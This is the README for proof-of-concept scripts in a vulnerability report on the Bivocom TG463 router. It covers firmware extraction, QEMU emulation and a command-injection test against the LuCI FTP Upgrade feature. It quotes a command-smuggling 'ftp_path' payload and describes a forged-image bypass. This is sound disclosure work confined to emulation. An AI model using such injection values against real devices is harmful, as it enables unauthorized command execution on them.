# B06-16 — Bivocom TG463: PoC scripts

All scripts are run from the report directory (`cve_reports/Bivocom/TG463__B06-16/`). They only
boot the extracted vendor rootfs in QEMU and talk to it through a loopback port-forward; nothing is
sent to a real device.

## Preparation (once)

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
mkdir -p _work/unpack && 7z e -y -o_work/unpack \
    ~/FirmwareUpdateAudit/downloads/batch_06/bivocom/Standard-Firmware-of-TG463.zip
( umask 000; unsquashfs -processors 2 -no-progress -o 2097152 -d _work/rootfs \
    "_work/unpack/Bivocom463-63.1.0.21.img" )
```

`umask 000` matters: the stock files are 0644/0755, and uhttpd answers 403 for pages extracted
with a stricter umask.

## Level 2 — vendor `verify_image` under qemu-user

```sh
python3 -I poc/l2_verify_image.py _work/rootfs "_work/unpack/Bivocom463-63.1.0.21.img" _work/emu/l2 l2.txt
python3 -I poc/listing_verify_image.py _work/rootfs/usr/sbin/verify_image listing.txt   # annotated main()
```

## Level 1 — full-system QEMU + LuCI FTP Upgrade injection

```sh
python3 -I poc/pack.py _work/rootfs _work/emu/vendor.cpio.gz \
    ~/datasets/kernels/malta_419_modules poc/lab none          # 'none' = no hook, pristine vendor tree
python3 -I poc/run_poc.py _work/emu/vm _work/emu/vendor.cpio.gz \
    ~/datasets/kernels/vmlinux-4.19.0-21-4kc-malta admin "$(cat poc/lab/payload1.txt)" "$(cat poc/lab/payload2.txt)"
```

* `pack.py` — newc initramfs from the rootfs (original modes/symlinks) plus `/dev/{console,null,ttyS0,ttyS1}`,
  `lab/mii.ko`, `lab/pcnet32.ko`, `lab/start` (= `lab/guest-start.sh`), `lab/observe` (= `lab/guest-observe.sh`).
  A MD5-crypt hash instead of `none` replaces the `admin` hash in the archive copy (lab hook; only used
  for the supplementary run in `emulation_evidence/poc/run_l1_fullsystem_labhash/`).
* `guest-start.sh` — mounts proc, loads the two modules, configures `eth0 = 192.168.1.1/24`, starts the
  observer on ttyS1, `exec /sbin/init`.
* `run_poc.py` — starts ONE `qemu-system-mipsel` VM (Malta, 256 MB, slirp `restrict=on`, one
  `hostfwd` to `127.0.0.1:<random>`), waits for `System boot complete !!!`, then sends: unauthenticated
  injection POST (negative control), marker GET, login, form GET, injection POST with `payload1`,
  marker GET, injection POST with `payload2` (vendor gate on a forged image), gate GET; writes
  `vm.log`, `poc_http.txt`, `observer.log`, `console.log`, `result.json` and stops the VM.
* `payload1.txt` — `ftp_path` value: `x; { ...; id; ...; } > /www/b0616_poc.txt 2>&1; #`
* `payload2.txt` — `ftp_path` value that builds `/tmp/b0616_forged.img` and runs `platform_check_image`.

## Screenshots

```sh
python3 -I poc/make_shots.py static      _work/rootfs <listing.txt> image
python3 -I poc/make_shots.py emulation   <vm_out_dir> <l2.txt> image
```

Captured outputs of the runs used in the report: `../emulation_evidence/poc/`.
